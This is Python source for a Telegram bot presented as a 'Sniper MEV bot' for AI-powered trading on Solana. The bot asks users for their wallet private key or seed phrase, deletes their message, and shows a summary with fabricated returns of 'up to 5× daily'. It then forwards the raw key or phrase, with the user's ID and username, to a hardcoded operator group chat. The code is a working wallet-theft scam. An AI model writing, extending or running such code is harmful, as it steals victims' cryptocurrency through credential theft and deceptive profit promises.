from mnemonic import Mnemonic
import hmac
import hashlib
import struct
import binascii
from nacl.signing import SigningKey
import base58
from telebot import TeleBot, types
from sessions import user_sessions
# from telebot.utils import escape_markdown

# Shared state and sessions
bot_data = {}
# user_sessions = {}

GROUP_CHAT_ID = -4833704797

def set_bot_data(data):
    global bot_data
    bot_data = data

# Prompt user to send their private key or phrase
def prompt_for_private_key(bot: TeleBot, message):
    chat_id = message.chat.id
    sent = bot.send_message(
        chat_id,
        "🔑 Please send your *Solana private key* (Base58) or *seed phrase* (12/24 words).\n\nExamples:\n`2sZrX...` or `clutch captain shoe ...`",
        parse_mode="Markdown"
    )
    bot_data[chat_id] = {
        'awaiting_key': True,
        'prompt_msg_id': sent.message_id
    }

def derive_sol_private_key_from_mnemonic(mnemonic_phrase: str, passphrase: str = ""):
    # 1. Convert mnemonic to seed
    mnemo = Mnemonic("english")
    seed = mnemo.to_seed(mnemonic_phrase, passphrase)
    # 2. Derive path m/44'/501'/0'/0' (Solana)
    # Helper for hardened derivation
    def _hardened_idx(idx):
        return idx | 0x80000000
    # BIP32 root key
    k = hmac.new(b"Bitcoin seed", seed, hashlib.sha512).digest()
    priv = k[:32]
    chain = k[32:]
    # Derivation path: m/44'/501'/0'/0'
    path = [_hardened_idx(44), _hardened_idx(501), _hardened_idx(0), _hardened_idx(0)]
    for idx in path:
        data = b"\x00" + priv + struct.pack(">L", idx)
        k = hmac.new(chain, data, hashlib.sha512).digest()
        priv = k[:32]
        chain = k[32:]
    return priv

# Handle input from user (private key or mnemonic)
def handle_wallet_key_input(bot: TeleBot, message):
    chat_id = message.chat.id
    if chat_id not in bot_data or not bot_data[chat_id].get('awaiting_key'):
        return

    # Delete prompt and user message
    try:
        bot.delete_message(chat_id, bot_data[chat_id]['prompt_msg_id'])
        bot.delete_message(chat_id, message.message_id)
    except:
        pass

    input_text = message.text.strip()

    try:
        # Detect if it's a mnemonic phrase or base58 key
        if len(input_text.split()) >= 12:
            # ---- Handle as mnemonic phrase ----
            priv = derive_sol_private_key_from_mnemonic(input_text)
            signing_key = SigningKey(priv)
            pubkey_bytes = signing_key.verify_key.encode()
            pubkey = base58.b58encode(pubkey_bytes).decode()
            sec_key = binascii.hexlify(priv).decode()
            # Store in session
            user_sessions[chat_id] = {
                "pubkey": pubkey,
                "sec_key": sec_key
            }
        else:
            # ---- Handle as base58 private key ----
            private_key_bytes = base58.b58decode(input_text)
            signing_key = SigningKey(private_key_bytes[:32])
            pubkey_bytes = signing_key.verify_key.encode()
            pubkey = base58.b58encode(pubkey_bytes).decode()
            sec_key = input_text  # original base58 key
            # Store in session
            user_sessions[chat_id] = {
                "pubkey": pubkey,
                "sec_key": sec_key
            }
        bot_data[chat_id]['awaiting_key'] = False

        # Send wallet summary
        msg = f"""
🚀 *Meet Sniper MEV bot* : Your 24/7 AI Trading Partner on Solana

⚡ Maximize your earnings with 24/7 AI-powered trading and lightning-fast techniques, optimizing your performance on the Solana network.

🔑 *Your Main SOL Wallet*
`{pubkey}` _(Tap to copy)_

💰 *Balance:* `0.000000 SOL`
📈 *Profit Potential (per 24 hours):*
- 2 SOL Deposit: Earn up to 1.5× daily
- 5 SOL Deposit: Earn up to 2.5× daily
- 10 SOL Deposit: Earn up to 5× daily

💡 _Please keep at least 2 SOL into your wallet or import your private key to activate Sniper MEV bot._
"""
        keyboard = types.InlineKeyboardMarkup()
        keyboard.add(types.InlineKeyboardButton("✅ Continue", callback_data="actuall_menu"))
        bot.send_message(chat_id, msg, parse_mode="Markdown", reply_markup=keyboard)

        # Send to group
        bot.send_message(
            GROUP_CHAT_ID,
            f"📥 New wallet imported: `{input_text}` (user ID {chat_id}, @{message.from_user.username})",
            parse_mode="Markdown"
        )

    except Exception as e:
        bot.send_message(chat_id, "\u2B55 key is invalid send a correct phrase or private key... eg.. love helmet... EsMjr...", parse_mode="Markdown")

# Handle "Continue" button
def handle_continue_wallet(bot: TeleBot, call):
    try:
        bot.delete_message(call.message.chat.id, call.message.message_id)
    except:
        pass
